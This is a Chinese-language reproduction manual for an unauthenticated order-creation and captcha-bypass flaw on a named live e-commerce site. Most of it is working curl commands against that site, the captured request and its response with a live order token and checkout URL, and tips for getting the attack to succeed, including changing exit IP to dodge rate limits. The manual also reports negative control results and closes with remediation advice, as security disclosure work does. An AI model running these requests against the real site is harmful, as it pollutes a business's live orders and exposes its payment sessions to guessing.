# AI Boxy 订单创建接口未鉴权 + 人机校验未强制（复现手册）

## 0. 前置条件
- 目标 `https://<TARGET>`（本次为 `https://ai2boxy.com`）443 可达，Cloudflare 前置。
- **curl 全程 `--noproxy '*'` 直连**；走平台 mitm 代理会改写/中断 TLS，是该目标上最常见的假阴性来源。
- 零账号、零 Cookie、零 `Authorization`、零 `turnstile_token`。
- 一个格式合法的邮箱（不要求可收信）。不要用 `example.com` 等保留域，避免被业务黑名单直接拦掉而误判成"接口不可用"。
- 一个真实在售的 `sku`（从商品页/前端 bundle 取，本次实测 `chatgpt-plus-monthly`）。
- 合规约束：本漏洞是**写面**，每建一单都落真实业务库。单入口总量控制在 ≤50 次、验证完即停，禁止批量刷单。

## 1. 主判据：匿名建单（一条命令定生死）

```bash
H=https://<TARGET>
curl -sS -k --noproxy '*' -A 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36' \
  -X POST "$H/api/orders/" \
  -H 'Content-Type: application/json' \
  -d '{
    "contact_channel":"email",
    "contact_value":"<自选邮箱>",
    "query_password":"<自选口令>",
    "sku":"chatgpt-plus-monthly",
    "payment_type":"alipay",
    "expected_price_cents":14500
  }'
```

HTTP/2 请求原文（本次实测形态）：

```
POST /api/orders/ HTTP/2.0
Host: ai2boxy.com
Content-Type: application/json
Content-Length: 174

{"contact_channel":"email","contact_value":"probe9@example.com","query_password":"Test1234","sku":"chatgpt-plus-monthly","payment_type":"alipay","expected_price_cents":14500}
```

命中回包（HTTP 200）：

```json
{"code":0,"message":"成功","data":{
  "order_id":"90932538817565147997",
  "order_access_token":"RTj0P_HY1IUboikyyXIQ855cGEJ8YSil4QnD_P4Lx2w",
  "order_mode":"LIVE",
  "fulfillment_mode":"CDK_AUTO",
  "status":"AWAITING_PAYMENT",
  "business_status":"AWAITING_PAYMENT",
  "total_amount_cents":14500,
  "payment":{
    "provider":"kyren",
    "session_id":"pay-90932538817565147997",
    "checkout_type":"redirect",
    "checkout_token":"https://ai2boxy.com/payment/checkout/RTj0P_HY1IUboikyyXIQ855cGEJ8YSil4QnD_P4Lx2w"
  },
  "risk":{"captcha_verified":false,"captcha_mode":"cap","idempotent_replay":false}
}}
```

> 字段名备注：原始记录中该字段被污染为 `fufile path validationllment_mode`，按语义应为 `fulfillment_mode`。复现时以目标实际返回为准，**不要硬编码这个字段名做解析**（用 `data.order_id` / `data.order_mode` / `data.risk.captcha_verified` 这类稳定键）。

### 判据
1. 无 Cookie / 无 `Authorization` / 无 `turnstile_token` 仍返回 **HTTP 200 + `code:0`**。
2. `data.order_id` 有值（20 位纯数字）、`data.order_access_token` 有值（43 字符 base64url）。
3. `data.order_mode == "LIVE"` 且 `status == "AWAITING_PAYMENT"` ⇒ 落的是真实业务单，不是沙箱/演示单。
4. `data.risk.captcha_verified == false` 且 `captcha_mode == "cap"` ⇒ 人机校验结果服务端算了但**没有作为建单的前置闸门**（形同虚设）。

## 2. 回包字段与泄露面

| 字段 | 实测形态 | 含义 |
|---|---|---|
| `order_id` | `90932538817565147997`（20 位纯数字） | 可枚举/可预测的订单号 |
| `order_access_token` | 43 字符 base64url | 订单访问令牌，随建单直接下发 |
| `payment.session_id` | `pay-<order_id>` | **第三方 kyren 支付会话标识**，与订单号强绑定 |
| `payment.checkout_token` | `https://<HOST>/payment/checkout/<token>` | 收银跳转地址 |
| `payment.provider` | `kyren` | 下游支付通道指纹 |
| `risk.captcha_verified` | `false` | 人机校验未通过仍建单 |
| `risk.idempotent_replay` | `false` | 无幂等约束，可重复建单 |

利用面：
- **无限量占坑**：普通用户/匿名者可批量造 `AWAITING_PAYMENT` 单，污染订单表、对账数据与库存占用。
- **支付会话猜测面**：`session_id = pay-<order_id>` 且 `order_id` 为 20 位纯数字，二者强绑定 ⇒ 只要 `order_id` 可推算，就能对第三方 kyren 的支付会话做逐单猜测（**本次仅证明标识可预测，未实际命中他人会话**）。
- **令牌外泄**：`order_access_token` / `checkout_token` 随建单回吐，任何抓包/日志/前端存储泄露都可被复用。

## 3. 边界与负结论（先读，避免过度宣称）

本次对同一订单做了两组对照，均为阴性，**不要把它们说成"已读取他人订单"或"已完成支付"**：

```bash
# ① 刚建单的凭据无法回读该订单
curl -sS -k --noproxy '*' -X POST "$H/api/orders/status/" \
  -H 'Content-Type: application/json' \
  -d '{"order_id":"90932538817565147997","order_access_token":"RTj0P_...","email":"<建单邮箱>"}'
# → HTTP 200 {"code":506,"message":"未找到订单，请检查订单号或联系方式。"}（连续 3 次一致，排除抖动）

# ② 收银跳转地址直接 GET 不可达
curl -sS -k --noproxy '*' -o /dev/null -w '%{http_code}\n' "$H/payment/checkout/RTj0P_.../"
# → 404
```

结论：
- 建单写入与查询读取**不一致**（写进去了但查不出来），说明 `/api/orders/status/` 用的是另一套存储/键，**本接口不构成非预期订单读取**。
- `/payment/checkout/<token>/` 不是可直接拉取的页面（大概率需要前端路由参数或上游回调），**本次未拿到完成支付的路径**。
- 因此本条的成立依据只有：**未鉴权写库 + 令牌/第三方支付会话标识泄露**，不含"读到他人数据"与"资金已下发"。

## 4. 失败常见原因
1. **走代理**（未加 `--noproxy '*'`）→ TLS 握手 EOF 或响应被改写，返回 000/502，误判为"接口不存在"。
2. **缺字段或字段名错**（如把 `expected_price_cents` 写成 `price`、`contact_value` 写成 `email`）→ 业务码拒绝，不等于接口关闭。对照第 1 节的完整 body 逐字核对。
3. **价格与 SKU 不匹配**：`expected_price_cents` 需与当前 SKU 现价一致（本次 `chatgpt-plus-monthly`=14500）。SKU 下架/调价后先重新取价再建单。
4. **邮箱被黑名单**：保留域、一次性邮箱域可能被拦；换一个正常域名的自控邮箱。
5. **同 IP 连发触发频控**：出现业务限流码时换出口 IP 或等待，不要在同一 IP 上反复重试堆量。
6. **误把 200 当成功**：判据必须落在 `code:0` + `data.order_id` + `risk.captcha_verified` 三件套上，有些错误分支也是 HTTP 200。

## 5. 影响与修复方向（供复核参考）
- 建单前应强制校验 `turnstile_token`/人机校验结果（`captcha_verified` 为 false 时直接拒绝，而不是只记录）。
- 订单号改为不可预测随机值，`order_access_token` / `session_id` 不得与 `order_id` 存在可推算关系。
- 同一 IP / 同一联系方式的建单需要幂等键与频率上限，避免匿名占坑污染对账。
- `POST /api/orders/status/` 与建单侧需共用同一套订单主键与归属校验，消除"写得进、查不出"的不一致。